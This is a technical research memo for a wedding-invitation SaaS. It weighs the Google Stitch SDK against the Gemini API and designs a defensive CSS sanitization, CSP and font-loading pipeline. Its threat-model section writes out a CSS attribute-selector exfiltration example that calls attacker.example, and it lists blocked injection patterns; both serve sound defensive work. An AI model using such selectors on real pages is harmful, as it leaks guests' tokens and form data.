# Research: Google Stitch API & CSS-Override Pipeline Feasibility

> **Wayfinder Ticket:** [#2 — Research Google Stitch API and CSS-override pipeline feasibility](https://github.com/keynesfariz/thy-wedding/issues/2)
> **Scope:** Feasibility of integrating Google Stitch programmatically from a multi-tenant Next.js 16 backend to generate CSS overrides for ThyWedding's AI Design Canvas, primary-source fallback comparison, and safe CSS sanitization, scoping, and Google Fonts loading.

---

## Executive Summary & Recommendation

**Verdict: Do NOT use Google Stitch as the production runtime backend for ThyWedding's multi-tenant AI Design Canvas.**

Primary-source inspection of Google Labs' official [`@google/stitch-sdk`](https://github.com/google-labs-code/stitch-sdk) (v0.4.0), its live MCP tool manifest (`tools-manifest.json`), official [`stitch-skills`](https://github.com/google-labs-code/stitch-skills), and the [`gemini-cli-extensions/stitch`](https://github.com/gemini-cli-extensions/stitch) repository reveals **four hard blockers** for multi-tenant SaaS production use:

1. **Non-scalable free-only daily quota with no paid tier:** Stitch is a free Google Labs experimental preview with a per-account daily credit cap (~350–400 credits/day, resetting midnight UTC) and no pay-as-you-go upgrade path. A single busy launch day or ~50 couples iterating on **Design Versions** would exhaust the platform's shared quota.
2. **Unsupported experimental status & single-user auth model:** The official `@google/stitch-sdk` README explicitly declares *"This is not an officially supported Google product."* API keys are tied to an individual Google account's managed project (*"Ideal for personal use and quick setup"*), with no commercial SLA, no documented multi-tenant GCP service-account billing model, and ongoing breaking protocol churn (`/mcp/v1` migrating to `/mcp/v2` Canvas projects).
3. **Fundamental input/output mismatch with ThyWedding's locked CSS-override rendering model:** Stitch's `generate_screen_from_text` MCP tool is **text-only** (uploading `.png`/`.jpg`/`.webp` reference images requires an undocumented private REST endpoint `POST /v1/projects/{projectId}/screens:batchCreate` plus stateful canvas-node referencing) and outputs **complete, self-contained Tailwind HTML documents** (`<script id="tailwind-config">` + inline utility classes + `data-stitch-id` attributes) rather than pure CSS overrides for ThyWedding's fixed semantic React `className`/`id` hooks. Extracting and remapping Stitch HTML onto predefined hooks would still require a brittle second LLM or AST translation pass on top of Stitch's slow (up to 5-minute default timeout) stateful pipeline.
4. **Commercial privacy gap:** Unlike Paid-Tier Gemini API, Google Labs experiments do not provide contractual paid-tier guarantees that uploaded couple reference images and prompts are excluded from model training.

### Recommended Production Architecture for ThyWedding V1

- **Primary Runtime AI Engine:** Call the **Google Gemini API (Paid Tier)** directly via **Vercel AI SDK** (`ai` + `@ai-sdk/google`) or the official **`@google/genai`** SDK. Notably, Stitch *itself* is powered by Gemini 3 Flash/Pro models (`GEMINI_3_FLASH`, `GEMINI_3_PRO`, `GEMINI_3_1_PRO`, `GEMINI_3_8_FLASH` as declared in `stitch-sdk`). Direct Gemini API calls give ThyWedding native multimodal image inputs (`image/png`, `image/jpeg`, `image/webp`), strict Zod/JSON Schema **Structured Outputs** targeting ThyWedding's exact semantic CSS hook manifest, Paid-Tier zero-training privacy, scalable Tier 1–3 pay-as-you-go quotas, and predictable unit economics (~\$0.01–\$0.06 USD per **Design Version** — easily covered by IDR **AI Credit** pricing).
- **Optional Offline Role for Stitch:** SaaS Admins authoring **Studio Designs** for the **Shared Gallery** can optionally prototype layouts offline in Stitch UI/MCP and convert the visual system into seed CSS **Studio Designs**.
- **Defense-in-Depth CSS & Webfont Pipeline:**
  1. Generate **structured output** separating `cssOverrides`, `designTokens`, and structured `googleFonts` metadata (never raw `@import` or `<link>` strings).
  2. Run a **fail-closed, deny-by-default server-side AST CSS sanitizer** (`css-tree` or `postcss` + `postcss-value-parser` + `postcss-selector-parser`) before storing any **Design Version**: strip `@import` and `@font-face`, block **all** external/arbitrary `url()` functions (supplying approved **Wedding** photos strictly via trusted server-injected CSS variables like `--tw-hero-photo`), reject substring attribute selectors (`^=`, `$=`, `*=`) that enable **RSVP Token** / form exfiltration, rewrite `:root`/`html`/`body` to `.tw-invitation-root`, and prefix every rule under `.tw-invitation-root` (layered with Baseline 2026 `@scope`).
  3. Serve sanitized CSS from an immutable same-origin route (`/api/designs/[versionId]/style.css`) with strict route-level CSP (`style-src 'self' https://fonts.googleapis.com; font-src 'self' https://fonts.gstatic.com; img-src 'self' https://<project>.supabase.co`).
  4. Render live Desktop/Mobile previews inside an `<iframe>` using `srcdoc` with `sandbox=""` (or `sandbox="allow-scripts"` **never** combined with `allow-same-origin`).
  5. Validate AI-requested Google Fonts against a static allowlist synced from the Google Fonts Developer API and construct canonical `https://fonts.googleapis.com/css2?...&display=swap` `<link>` tags server-side (since `next/font/google` only supports build-time static font calls).

---

## 1. Google Stitch Programmatic Access

### 1.1 Official Surfaces & Protocol Architecture

Google Stitch ([stitch.withgoogle.com](https://stitch.withgoogle.com/)) is a Google Labs AI-native UI design canvas that exposes programmatic access through four official surfaces:

| Surface | Primary Source | Transport / Protocol | Maturity & Status |
|---|---|---|---|
| **Remote MCP Server** | `https://stitch.googleapis.com/mcp/v1` (and `/mcp/v2` Canvas) — [`constants.ts`](https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/src/constants.ts), [`generate-design/SKILL.md`](https://github.com/google-labs-code/stitch-skills/blob/main/plugins/stitch-design/skills/generate-design/SKILL.md) | MCP Streamable HTTP (`StreamableHTTPClientTransport`) | Active protocol migration between V1 (`generate_screen_from_text`) and V2 Canvas (`file_save`, `canvas_add`, `conversation_send_message`) |
| **TypeScript SDK (`@google/stitch-sdk`)** | [`google-labs-code/stitch-sdk`](https://github.com/google-labs-code/stitch-sdk) / [npm `@google/stitch-sdk`](https://www.npmjs.com/package/@google/stitch-sdk) | Wraps MCP client (`@modelcontextprotocol/sdk`) + private REST `httpPost` for uploads | v0.4.0 (Apache-2.0); README states: *"This is not an officially supported Google product."* |
| **Gemini CLI Extension** | [`gemini-cli-extensions/stitch`](https://github.com/gemini-cli-extensions/stitch) | Connects Gemini CLI to Stitch MCP server | Developer/personal CLI workflow |
| **Agent Skills & Proxy** | [`google-labs-code/stitch-skills`](https://github.com/google-labs-code/stitch-skills), `StitchProxy`, `stitchTools()` (Vercel AI SDK), `stitchAdkTools()` (ADK) | MCP stdio/HTTP proxy & tool adapters | Designed for interactive developer coding agents (Claude Code, Cursor, Antigravity) |

Per [`packages/sdk/generated/tools-manifest.json`](https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/generated/tools-manifest.json), the `/mcp/v1` server exposes **15 tools**:
- Project CRUD: `create_project`, `get_project`, `delete_project`, `list_projects`
- Screen ops: `list_screens`, `get_screen`, `generate_screen_from_text`, `edit_screens`, `generate_variants`
- Design systems: `upload_design_md`, `create_design_system`, `create_design_system_from_design_md`, `update_design_system`, `list_design_systems`, `apply_design_system`

### 1.2 Authentication & Multi-Tenant SaaS Constraints

From [`packages/sdk/src/auth.ts`](https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/src/auth.ts) and [`gemini-cli-extensions/stitch/README.md`](https://github.com/gemini-cli-extensions/stitch):

1. **API Key (`X-Goog-Api-Key` / `STITCH_API_KEY`):** Generated manually inside Stitch Settings (`stitch.withgoogle.com` → Profile → Stitch Settings → API Keys), backed by Google Cloud Managed Projects. The official CLI extension README explicitly characterizes this as: *"Ideal for personal use and quick setup."* Keys are scoped to the generating Google account's owned Stitch projects (`403 PERMISSION_DENIED` if the key does not own the project, per [`upload-handler.ts`](https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/src/upload-handler.ts)).
2. **OAuth 2.0 / Application Default Credentials (`Authorization: Bearer` + `X-Goog-User-Project`):** Configured via `gcloud auth login`, `gcloud beta services mcp enable stitch.googleapis.com`, granting `roles/serviceusage.serviceUsageConsumer` to a Google user principal (`user:your-email@gmail.com`), and `gcloud auth application-default login`.

**Multi-tenant SaaS blockers:**
- No documented Google Cloud **Service Account** server-to-server billing or enterprise multi-tenant quota pool exists for `stitch.googleapis.com`.
- All projects created via a single backend API key live inside one personal Stitch account's project namespace (`list_projects` lists all projects owned by that account), requiring manual tenant isolation and garbage collection of orphaned Stitch projects/screens.

### 1.3 Pricing, Quotas, Rate Limits & Operational Latency

- **Pricing:** Free-only Google Labs experimental tool; **no paid tier, no pay-as-you-go billing, and no ability to purchase extra credits**.
- **Quotas & Rate Limits:** Operates on a **daily per-account credit cap** (reported ~350–400 design credits/day, resetting midnight UTC; complex generations/redesigns consume multiple credits). Exceeding limits returns HTTP `429 RATE_LIMITED` or `403 PERMISSION_DENIED` (classified in [`error-mapping.ts`](https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/src/spec/error-mapping.ts)).
- **Latency & Non-Idempotency:** Default SDK request timeout in `StitchToolClient` is **`300,000` ms (5 minutes)** ([`stitch-sdk/README.md`](https://github.com/google-labs-code/stitch-sdk)). In [`client.ts`](https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/src/client.ts), auto-retry is strictly gated to `/^(get_|list_)/` with the explicit engineering comment:
  > *"Generative/mutating tools (`generate_*`, `edit_*`, `create_*`, ...) are NEVER auto-retried: a retried generation duplicates minutes of work, burns quota, and can orphan screens server-side."*
- **Interactive Clarification Interrupts:** `generate()`, `edit()`, `variants()`, and `apply()` can throw a `CLARIFICATION_REQUIRED` `StitchError` instead of producing screens, asking clarifying questions that expect a follow-up conversational turn ([`stitch-sdk/README.md`](https://github.com/google-labs-code/stitch-sdk)).

---

## 2. Input & Output Fidelity Against ThyWedding's Rendering Model

ThyWedding V1 locks a specific rendering architecture (see Map #1): **fixed, unstyled semantic React section components with predefined `className` and `id` hooks**, styled and laid out solely via AI-generated CSS overrides rendered inside a live preview iframe and published `/the-wedding-of/[slug]` page.

### 2.1 Multimodal Reference Image Inputs (PNG/JPG/WEBP)

- **Not natively supported on `generate_screen_from_text`:** In [`packages/sdk/generated/src/project.ts`](https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/generated/src/project.ts), `project.generate()` calls `generate_screen_from_text` with `{ projectId, prompt, deviceType, modelId }` — **text-only**.
- **Private REST workaround for images:** Uploading reference images relies on `project.upload(filePath)` in [`upload-handler.ts`](https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/src/upload-handler.ts) and [`spec/upload.ts`](https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/src/spec/upload.ts), which calls an undocumented **private REST endpoint** (`POST /v1/projects/{projectId}/screens:batchCreate`) accepting base64 payloads for `.png` (`image/png`), `.jpg`/`.jpeg` (`image/jpeg`), `.webp` (`image/webp`), and `.html`/`.htm` (`text/html`).
- **Stateful multi-step flow required:** After uploading a reference image as a `screenType: "IMAGE"` entity on the Stitch canvas, using it to guide generation requires either calling `screen.edit()`/`screen.variants()` (V1) or passing `canvasNodeIds` into `conversation_send_message` (V2 `/mcp/v2`, per [`upload-to-stitch/SKILL.md`](https://github.com/google-labs-code/stitch-skills/blob/main/plugins/stitch-design/skills/upload-to-stitch/SKILL.md) and [`manage-design-system/reference/tool-schema.md`](https://github.com/google-labs-code/stitch-skills/blob/main/plugins/stitch-design/skills/manage-design-system/reference/tool-schema.md)). Furthermore, `upload-handler.ts` reads files from local filesystem paths (`fs.readFile`), which is awkward in serverless/edge Next.js backends where **Wedding** reference images live in Supabase Storage.

### 2.2 Color Palettes, Vibes & Design Systems

- Stitch supports theme tokens and vibes via `create_design_system`, `update_design_system`, and `DESIGN.md` (`upload_design_md` / `create_design_system_from_design_md` in V1; `file_save("DESIGN.md")` + `canvas_add` + `contextPaths: ["DESIGN.md"]` in V2).
- Stitch's official [`generate-design/SKILL.md`](https://github.com/google-labs-code/stitch-skills/blob/main/plugins/stitch-design/skills/generate-design/SKILL.md) explicitly cautions against mixing hex codes/font names into the screen prompt when a design system is attached, expecting a two-step workflow (author/update Design System first, then generate/apply screens).

### 2.3 Output Format & Predefined `className` / `id` Hook Fidelity

Direct inspection of [`packages/sdk/examples/extract-tailwind.ts`](https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/examples/extract-tailwind.ts), [`packages/sdk/test/helpers/stitch-html.ts`](https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/test/helpers/stitch-html.ts), and [`stitch-api-reference.md`](https://github.com/google-labs-code/stitch-skills/blob/main/plugins/stitch-build/skills/react-components/resources/stitch-api-reference.md) proves what Stitch actually outputs:

1. **Full standalone HTML documents, NOT CSS override stylesheets:** `screen.readHtml()` / `screen.getHtmlUrl()` returns a signed URL to a complete HTML document containing:
   - Tailwind CDN + inline `<script id="tailwind-config">tailwind.config = {...}</script>`
   - Google Fonts `<link href="https://fonts.googleapis.com/css2?...">` tags in `<head>`
   - Arbitrary generated HTML markup using Tailwind utility classes and Stitch-owned `data-stitch-id` attributes (targeting a 2560px desktop base layout by default).
2. **Does NOT honor custom caller DOM contracts:** Stitch is engineered to invent both HTML structure and Tailwind utility classes together. Because ThyWedding V1 explicitly rules out arbitrary AI-generated HTML/JSX and requires **CSS overrides targeting fixed semantic `className` and `id` hooks** (e.g., `#tw-hero`, `.tw-occasion-card`, `.tw-rsvp-form`), Stitch cannot directly produce the required artifact.
3. **Extraction/mapping overhead:** Using Stitch would force a mandatory **post-processing translation layer**:
   - Download Stitch HTML (`readHtml()`), parse `<script id="tailwind-config">` and Google Fonts `<link>` tags, AND feed the Stitch HTML + screenshot + ThyWedding's semantic hook manifest into a **second LLM call** (e.g., Gemini) to translate Stitch's Tailwind HTML into scoped CSS rules for ThyWedding's hooks.
   - That two-stage pipeline doubles latency, doubles failure points, and still delegates the actual CSS-hook mapping to Gemini anyway!

---

## 3. Viability Verdict & Primary-Source Fallback Comparison

Because Stitch itself invokes Gemini models under the hood (`GEMINI_3_FLASH`, `GEMINI_3_PRO`, `GEMINI_3_1_PRO`, `GEMINI_3_8_FLASH` — verified in [`project.ts`](https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/generated/src/project.ts)), calling the **Google Gemini API (Paid Tier)** directly eliminates Stitch's Labs quota wall, stateful canvas overhead, private REST image-upload hack, and HTML-to-CSS mismatch.

### Side-by-Side Comparison

| Dimension | Google Stitch (`@google/stitch-sdk` / MCP) | Google Gemini API Paid Tier (`@ai-sdk/google` or `@google/genai`) |
|---|---|---|
| **Product Status & SLA** | Google Labs experimental preview; SDK README: *"not an officially supported Google product"* ([source](https://github.com/google-labs-code/stitch-sdk)) | Production commercial developer API under [Gemini API Additional Terms](https://ai.google.dev/gemini-api/terms) |
| **Multi-Tenant SaaS & Data Privacy** | Personal Google account API key / OAuth; no paid zero-training guarantee | Paid Tier explicitly **does NOT train on prompts, uploaded images, or outputs**; commercial SaaS permitted ([source](https://ai.google.dev/gemini-api/terms)) |
| **Quotas & Scaling** | Free-only ~350–400 credits/day per account; **no paid upgrade path** | Pay-as-you-go Tier 1–3 RPM/TPM/RPD quotas scaling with billing ([rate limits](https://ai.google.dev/gemini-api/docs/rate-limits)) |
| **Multimodal Reference Images (`PNG`/`JPG`/`WEBP`)** | Not in `generate_screen_from_text`; requires private REST `screens:batchCreate` upload + canvas node ref ([source](https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/src/upload-handler.ts)) | Native inline (`Uint8Array`/base64) or Files API support for `image/png`, `image/jpeg`, `image/webp`, `image/heic`, `image/heif` ([image understanding](https://ai.google.dev/gemini-api/docs/image-understanding)) |
| **Predefined `className` / `id` Hook Fidelity** | Poor — generates standalone Tailwind HTML + `<script id="tailwind-config">`; requires secondary translation pass ([source](https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/test/helpers/stitch-html.ts)) | High — system prompt + exact Hook Manifest + Zod/JSON Schema **Structured Outputs** emit pure CSS overrides + validated font metadata directly ([structured outputs](https://ai.google.dev/gemini-api/docs/structured-output)) |
| **Latency & Retries** | Tens of seconds to minutes (300s default timeout); non-idempotent canvas mutations cannot safely auto-retry ([source](https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/src/client.ts)) | Stateless ~3–15s per generation; clean idempotent retries + streaming progress |
| **Unit Economics (per Design Version)** | \$0 until hard daily cap breaks production | Predictable per-token pricing: Flash tiers ~\$0.30–\$1.50/1M in, \$2.50–\$9.00/1M out; Pro tiers ~\$1.25–\$2.00/1M in, \$10.00–\$12.00/1M out + context caching ([pricing](https://ai.google.dev/gemini-api/docs/pricing)) |

### Recommended Generation Contract (Vercel AI SDK + `@ai-sdk/google`)

Per [Vercel AI SDK docs](https://ai-sdk.dev/providers/ai-sdk-providers/google-generative-ai), use `generateText` with `Output.object({ schema })` (note: legacy `generateObject` is deprecated in AI SDK v6) and multimodal `messages` containing the couple's uploaded reference images (`Uint8Array` / signed Supabase URL) plus a cached system prompt containing ThyWedding's **Semantic Hook Manifest**:

```ts
import { google } from "@ai-sdk/google";
import { generateText, Output } from "ai";
import { z } from "zod";

const DesignVersionSchema = z.object({
  summary: z.string().max(240),
  googleFonts: z
    .array(
      z.object({
        family: z.string(), // validated server-side against static Google Fonts allowlist
        weights: z.array(z.number().int().min(100).max(900)).min(1).max(4),
        italic: z.boolean().default(false),
      }),
    )
    .max(3),
  cssOverrides: z.string(), // passed through server-side AST CSS sanitizer before persistence
});

const { output } = await generateText({
  model: google("gemini-2.5-flash"), // or Gemini 3 Flash / Pro tier for high-fidelity pass
  output: Output.object({ schema: DesignVersionSchema }),
  system: THYWEDDING_HOOK_MANIFEST_SYSTEM_PROMPT,
  messages: [
    {
      role: "user",
      content: [
        { type: "text", text: structuredVibeAndPalettePrompt },
        ...referenceImageBuffers.map((img) => ({
          type: "image" as const,
          image: img.bytes,
          mediaType: img.mimeType, // "image/png" | "image/jpeg" | "image/webp"
        })),
      ],
    },
  ],
});
```

**Estimated cost per Design Version:** ~5,000 input tokens (hook manifest + couple vibe prompt + 1–2 reference images) and ~4,000 output tokens (complete responsive CSS overrides for all **Wedding** sections):
- **Flash tier:** ~\$0.01–\$0.04 USD (~Rp 160–Rp 640 IDR)
- **Pro tier (optional "High Fidelity" mode):** ~\$0.05–\$0.06 USD (~Rp 800–Rp 960 IDR)
- **Context caching** on the immutable Hook Manifest system prompt reduces repeated input token cost by up to 90% ([Gemini API pricing](https://ai.google.dev/gemini-api/docs/pricing)).

---

## 4. Safe CSS Sanitization, Scoping & Webfont Loading

Even though ThyWedding's AI generates the CSS rather than end-users typing raw CSS, **prompt injection via couple text prompts or reference-image OCR** means AI-generated CSS MUST be treated as **untrusted input** (OWASP defense-in-depth).

### 4.1 Threat Model (Primary Sources)

Per [OWASP WSTG — Testing for CSS Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/05-Testing_for_CSS_Injection):

1. **Blind Data Exfiltration (`url()` + attribute selectors):** Rules like `input[name="rsvpToken"][value^="a"] { background-image: url("https://attacker.example/a"); }` leak hidden **RSVP Tokens**, guest emails, or CSRF tokens character-by-character without JavaScript.
2. **External Stylesheet Injection (`@import`):** Fetches arbitrary attacker-controlled stylesheets, bypassing server-side sanitization and enabling chained exfiltration.
3. **Additional URI / Network Vectors:** `image-set()`, `cursor: url()`, `mask-image: url()`, `filter: url()`, `list-style-image: url()`, and `@font-face { src: url(...); unicode-range: ... }` (text-content exfiltration via font-glyph probing).
4. **UI Escape, Clickjacking & Global Bleed:** Styling `html`, `body`, `*`, or `:root` leaks into host UI; `position: fixed; inset: 0; z-index: 999999` overlays navigation/modals; `pointer-events: none` breaks RSVP forms.
5. **Regex Sanitizer Bypass:** CSS supports hex escapes (`\75\72\6c`), comments (`u/**/rl()`), and malformed grammar recovery. Regex filtering is inherently unsafe — **AST parsing and re-serialization is mandatory**.

### 4.2 Server-Side AST CSS Sanitization Pipeline (Fail-Closed)

Run this deterministic pipeline on the server **before saving any `Design Version` to Supabase** (and re-run on schema version upgrades):

- **Recommended Parser Stack:** [`css-tree`](https://github.com/csstree/csstree) (W3C CSS Syntax Level 3 compliant AST parser, lexer, walker, and serializer) **or** [`postcss`](https://postcss.org/) + `postcss-selector-parser` + `postcss-value-parser` (or [`lightningcss`](https://lightningcss.dev/) for high-throughput normalization). `css-tree` is pure JS/ESM (zero native binary issues on Vercel/serverless) and validates W3C CSS grammar natively.
- **Size & Complexity Budgets (DoS Guard):** Reject inputs exceeding `128 KB`, more than `600` rules, or nesting depth `> 4`.
- **Rule-by-Rule Allowlist Policy:**

| CSS Construct | Policy | Rationale |
|---|---|---|
| **At-rules** | **Allow ONLY** `@media`, `@container`, `@supports`, `@keyframes`. **Drop** `@import`, `@font-face`, `@charset`, `@namespace`, `@document`, `@page`. | Prevents remote stylesheet injection, font-based exfiltration, and print/page hijacking. Google Fonts are loaded strictly via validated `<link>` tags (Section 4.4). |
| **`url()`, `image-set()`, `src()`, `cross-fade()`** | **Deny ALL external / `javascript:` / `vbscript:` / `data:` URLs** in AI-generated CSS. | Eliminates 100% of CSS network exfiltration vectors. **Pattern for Wedding photos/textures:** ThyWedding's server injects approved Supabase Storage media URLs as CSS custom properties on `.tw-invitation-root` (`--tw-hero-photo: url(...)`, `--tw-couple-photo: url(...)`), and AI CSS references `var(--tw-hero-photo)` safely. |
| **Safe CSS Functions** | Allow `var()`, `calc()`, `min()`, `max()`, `clamp()`, `linear-gradient()`, `radial-gradient()`, `conic-gradient()`, `repeating-*-gradient()`, `rgb()`, `rgba()`, `hsl()`, `hsla()`, `oklch()`, `oklab()`, `color-mix()`, `cubic-bezier()`, `steps()`, transform/filter primitives (`blur()`, `brightness()`, `contrast()`, `drop-shadow()`, `saturate()`, `sepia()` — excluding `url()`). | Full expressive visual styling for wedding invitations with zero network surface. |
| **Selectors** | Parse every selector AST. **Drop** any rule containing substring/value attribute matchers (`^=`, `$=`, `*=`, `~=`, `\|=`) or referencing `[value]`, `[href]`, `[src]`, `[action]`, `[data-rsvp-token]`. Allow ONLY an explicit allowlist of benign state attributes (`[data-state]`, `[aria-expanded]`, `[aria-selected]`, `[data-occasion-type]`, `[data-section]`). | Neutralizes OWASP attribute-selector token exfiltration even if CSP were misconfigured. |
| **Root & Bleed Rewriting** | Rewrite `:root`, `html`, `body` selectors to `.tw-invitation-root`. Prefix every non-keyframe selector with `.tw-invitation-root` (e.g., `.tw-hero` → `.tw-invitation-root .tw-hero`). | Guarantees zero style bleed onto Next.js shell, Studio chrome, or shared modals. |
| **Escape / Overlay Guards** | Reject legacy `expression()`, `-moz-binding`, `behavior`. Clamp `z-index` to `<= 40` (reserving `50+` for ThyWedding modals/toasts). Disallow `position: fixed` (or constrain inside a container with `transform: translateZ(0)` / `contain: layout style`). | Prevents AI CSS from hijacking screen overlays or blocking RSVP/Wish actions. |
| **Serialization** | Re-serialize strictly from the sanitized AST (`csstree.generate(ast)`) and verify absence of `</style` sequences. | Eliminates parser-differential smuggling and raw-string escapes. |

### 4.3 Scoping Styles: Live Preview Iframe vs. Published Next.js App Router Page

#### A. Desktop / Mobile Live Preview Iframe (AI Design Canvas)

- **Why an `<iframe>` is essential:** Responsive `@media (max-width: ...)` queries, viewport units (`vw`/`dvh`), and mobile/desktop viewport toggling in the Studio Canvas only mirror real devices accurately inside an iframe with explicit viewport width (`390px` Mobile / `1280px` Desktop).
- **MDN / WHATWG Sandboxing Rule:** Per [MDN `<iframe>` documentation](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe), **NEVER combine `allow-scripts` and `allow-same-origin`** on a same-origin iframe — doing so allows the embedded document to remove its own `sandbox` attribute and access parent Studio cookies/session tokens.
- **Recommended Preview Configuration:**
  - **Static visual preview (default, strongest isolation):** Render the fixed semantic wedding HTML + sanitized CSS + allowlisted Google Fonts `<link>` via `srcdoc` with `sandbox=""` (opaque `null` origin, scripts disabled, forms disabled, popups disabled, zero access to parent DOM or auth cookies).
  - **Interactive preview (if RSVP modal / Occasion tab preview is needed):** Use `sandbox="allow-scripts"` **WITHOUT `allow-same-origin`** (opaque `null` origin) and pass state updates over `window.postMessage` with explicit payload validation.
  - Attach a strict `<meta http-equiv="Content-Security-Policy" content="default-src 'none'; style-src 'unsafe-inline' https://fonts.googleapis.com; font-src https://fonts.gstatic.com; img-src https://<project>.supabase.co data:;">` inside `srcdoc` (no scripts permitted in static mode).

#### B. Published Wedding Page (`/the-wedding-of/[slug]`, Next.js 16 App Router)

- **Layered Scoping Strategy (AST Prefixing + CSS `@scope`):**
  1. Render all fixed semantic wedding sections inside `<div className="tw-invitation-root" data-design-version={versionId}>`.
  2. **Primary isolation (100% browser support):** Server-side AST prefixing (`.tw-invitation-root ...`) ensures reliable scoping even in older Android/iOS in-app WebViews (WhatsApp, Instagram, Line — common entry points for Indonesian wedding **Guests**).
  3. **Secondary isolation (Baseline 2026):** Optionally wrap the stylesheet in `@scope (.tw-invitation-root) to (.tw-system-portal)` ([W3C `css-cascade-6`](https://www.w3.org/TR/css-cascade-6/), [MDN `@scope`](https://developer.mozilla.org/en-US/docs/Web/CSS/@scope) — Baseline 2026 across all major modern browsers) to guarantee donut-scoping exclusion of any nested ThyWedding system portals (e.g., error banners, report-abuse dialogs).
- **CSS Delivery & Strict CSP Compatibility:**
  - **Avoid inline `<style>` tags on published ISR pages** if you want a strict CSP without `'unsafe-inline'` or dynamic per-request nonces (per [Next.js CSP Guide](https://nextjs.org/docs/app/guides/content-security-policy), nonces force dynamic rendering and disable static/ISR caching).
  - **Recommended:** Serve each immutable **Design Version**'s sanitized CSS from a dedicated same-origin route handler:
    `GET /api/designs/[versionId]/style.css`
    - Headers: `Content-Type: text/css; charset=utf-8`, `X-Content-Type-Options: nosniff`, `Cache-Control: public, max-age=31536000, immutable` (because **Design Versions** are immutable snapshots per `GLOSSARY.md`!).
    - Included in `/the-wedding-of/[slug]` via `<link rel="stylesheet" href={`/api/designs/${versionId}/style.css`} />`.
  - **Published Route CSP Header (Defense-in-Depth):**
    ```http
    default-src 'self';
    script-src 'self';
    style-src 'self' https://fonts.googleapis.com;
    font-src 'self' https://fonts.gstatic.com;
    img-src 'self' https://<project>.supabase.co blob: data:;
    connect-src 'self' https://<project>.supabase.co;
    object-src 'none';
    base-uri 'self';
    form-action 'self';
    frame-ancestors 'self';
    ```
    Even if a future bug ever slipped a `url("https://attacker.example/...")` past the CSS sanitizer, the browser's `img-src` / `style-src` / `font-src` CSP directives **block the outbound exfiltration request at the network layer**.

### 4.4 Safe Dynamic Google Fonts Loading

- **Why `next/font/google` cannot load AI-chosen fonts dynamically:** Per [Next.js Font Optimization docs](https://nextjs.org/docs/app/getting-started/fonts), `next/font/google` downloads and self-hosts fonts at **build time** and enforces a compiler restriction: *"Font loaders must be called and assigned to a const in the module scope."* It cannot accept dynamic runtime font family strings stored per **Design Version** in Supabase.
- **Recommended Safe Dynamic Pipeline:**
  1. **Static Allowlist Catalog:** Sync a lightweight JSON catalog (either a curated ~150 wedding-focused serif/script/sans subset or full catalog of `{ family, weights, italic }`) at build time from the official [Google Fonts Developer API](https://developers.google.com/fonts/docs/developer_api) (`https://www.googleapis.com/webfonts/v1/webfonts`).
  2. **Structured Selection & Validation:** The AI returns structured `googleFonts: [{ family, weights, italic }]` (capped at **max 3 families** and **max 4 weights per family** to protect mobile LCP). The server validates every `family` by exact match against the catalog and clamps `weights` to actually supported weights/axes. Unknown families are dropped (falling back to safe CSS font stacks).
  3. **Canonical CSS2 URL Construction:** Never persist or interpolate raw AI-provided URLs. Deterministically build a single combined [Google Fonts CSS2 API](https://developers.google.com/fonts/docs/css2) URL server-side using `encodeURIComponent` (`+` for spaces) and `&display=swap`:
     ```text
     https://fonts.googleapis.com/css2?family=Cormorant+Garamond:ital,wght@0,400;0,600;1,400&family=Plus+Jakarta+Sans:wght@400;500;600&display=swap
     ```
  4. **HTML `<link>` Delivery (Not CSS `@import`):** Render in `<head>` (both published page and preview iframe `srcdoc`):
     ```html
     <link rel="preconnect" href="https://fonts.googleapis.com" />
     <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin />
     <link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=...&display=swap" />
     ```
     Using `<link>` avoids CSS `@import`'s serial waterfall penalty and keeps `@import` completely forbidden in the CSS sanitizer.
  5. **CSS `font-family` Consistency Check:** During AST CSS sanitization, verify that any non-generic `font-family` names used in `cssOverrides` match either the validated `googleFonts` list or safe system fallbacks (`serif`, `sans-serif`, `monospace`, `cursive`), preventing unrequested font references or `@font-face` mismatches.

---

## 5. Key Architectural Implications for Wayfinder Map (#1)

1. **Supersede the "Google Stitch runtime" assumption in Map #1:** Record an ADR in `docs/adr/` adopting **Google Gemini API (Paid Tier) via Vercel AI SDK (`ai` + `@ai-sdk/google`)** as the runtime AI Design Canvas engine, reserving Google Stitch (if used at all) strictly for offline **Studio Design** prototyping by SaaS Admins.
2. **Define the Semantic Hook Manifest as a first-class contract:** Create a versioned TypeScript/JSON manifest of ThyWedding's fixed React section `id`s, `className`s, benign `data-*` state attributes, and server-injected media CSS variables (`--tw-hero-photo`, etc.). This single source of truth feeds both the Gemini system prompt and the AST CSS sanitizer's allowlist.
3. **Database Schema (`design_versions`):** Store structured `google_fonts_json` (validated catalog entries) alongside `raw_css` (optional audit/debug) and `sanitized_css` + `sanitizer_version` so published pages serve pre-sanitized immutable CSS directly from `/api/designs/[versionId]/style.css`.
4. **Security Verification:** Include automated regression tests for the CSS AST sanitizer covering OWASP CSS injection vectors (`url()`, `@import`, `@font-face`, hex escapes `\75\72\6c`, attribute substring selectors `[value^="a"]`, `:root`/`body` rewriting, `position: fixed`, `z-index` clamping, and `</style>` injection).

---

## Primary Sources Cited

- **Google Stitch SDK (Official Source & Manifest):**
  - Repository & Disclaimer: https://github.com/google-labs-code/stitch-sdk
  - npm Package (`@google/stitch-sdk` v0.4.0): https://www.npmjs.com/package/@google/stitch-sdk
  - MCP Tool Manifest (`tools-manifest.json`): https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/generated/tools-manifest.json
